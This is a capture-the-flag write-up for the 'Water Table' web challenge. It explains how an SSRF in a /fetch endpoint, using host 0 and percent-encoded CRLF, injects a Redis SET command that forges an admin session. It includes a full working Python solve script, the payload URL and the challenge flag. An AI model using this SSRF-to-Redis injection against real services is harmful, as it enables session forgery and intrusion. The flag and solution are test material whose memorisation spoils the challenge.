# Water Table — SSRF to Redis write-up

- **Category:** Web
- **Routes:** /login, /fetch, /console
- **Flag:** BlackHatIndia{l1mb0_t0_c0ns0l3_thr0ugh_r3d1s_e7b67ba4}

## Finding

The /fetch station probe blocks normal loopback addresses but accepts the host 0, which resolves to the local wildcard address. It also URL-decodes percent-encoded CRLF in the request path before writing the request to the destination socket. Sending that request to Redis on port 6379 injects a Redis inline command.

The home page and console use the same session key format. After creating a guest session, write u=admin&role=console to sess:<sid> through the SSRF, then request /console.

## Reproduce

Install the one dependency:

~~~sh
python3 -m pip install requests
~~~

Save this as water_table_solve.py. Pass the current lab URL with --base if the recorded lab host has expired.

~~~sh
python3 water_table_solve.py --base https://YOUR-LIVE-HOST
~~~

~~~python
#!/usr/bin/env python3
import argparse
import os
import re
import sys

import requests

DEFAULT_BASE = "https://l-8ef5c71fb2294e0f-8080.cb917a97.tb7.in"

def main():
    parser = argparse.ArgumentParser()
    parser.add_argument(
        "--base",
        default=os.environ.get("BASE_URL", DEFAULT_BASE),
        help="live challenge base URL (without a trailing slash)",
    )
    args = parser.parse_args()
    base = args.base.rstrip("/")

    session = requests.Session()
    session.get(base + "/", timeout=12)
    login = session.post(base + "/login", data={}, timeout=12)

    sid = session.cookies.get("sid")
    if not sid:
        raise SystemExit(
            f"No sid cookie after /login (HTTP {login.status_code}); "
            "check that the lab URL is live."
        )

    # The fetcher URL-decodes this path and sends the resulting CRLF to Redis.
    command = f"SET sess:{sid} u=admin&role=console"
    redis_url = (
        "http://0:6379/%0d%0a"
        + command.replace(" ", "%20")
        + "%0d%0a"
    )
    probe = session.get(
        base + "/fetch",
        params={"url": redis_url},
        timeout=12,
    )
    print("Injected Redis SET through /fetch; probe HTTP status:", probe.status_code)

    console = session.get(base + "/console", timeout=12)
    if console.status_code != 200:
        print(console.text[:1200], file=sys.stderr)
        raise SystemExit(
            f"Console returned HTTP {console.status_code}; "
            "check the URL and make sure the lab is live."
        )

    match = re.search(r"BlackHatIndia\{[^}]+\}", console.text)
    if not match:
        print(console.text[:1600], file=sys.stderr)
        raise SystemExit("The console opened but no flag string was found.")

    print("Flag:", match.group(0))

if __name__ == "__main__":
    main()
~~~

The relevant nested URL has this shape:

~~~text
http://0:6379/%0d%0aSET%20sess:<sid>%20u=admin&role=console%0d%0a
~~~

requests encodes that whole value as the outer /fetch query parameter. The application decodes it, then the URL parser decodes the path’s CRLF sequences while building the raw request to Redis. The resulting inline command is equivalent to:

~~~text
SET sess:<sid> u=admin&role=console
~~~

## Result

The console displayed the duty record and the flag:

~~~text
BlackHatIndia{l1mb0_t0_c0ns0l3_thr0ugh_r3d1s_e7b67ba4}
~~~

The approach was verified against the live instance during the solve. Challenge URLs are temporary; use the current host shown by CTF7 when replaying.
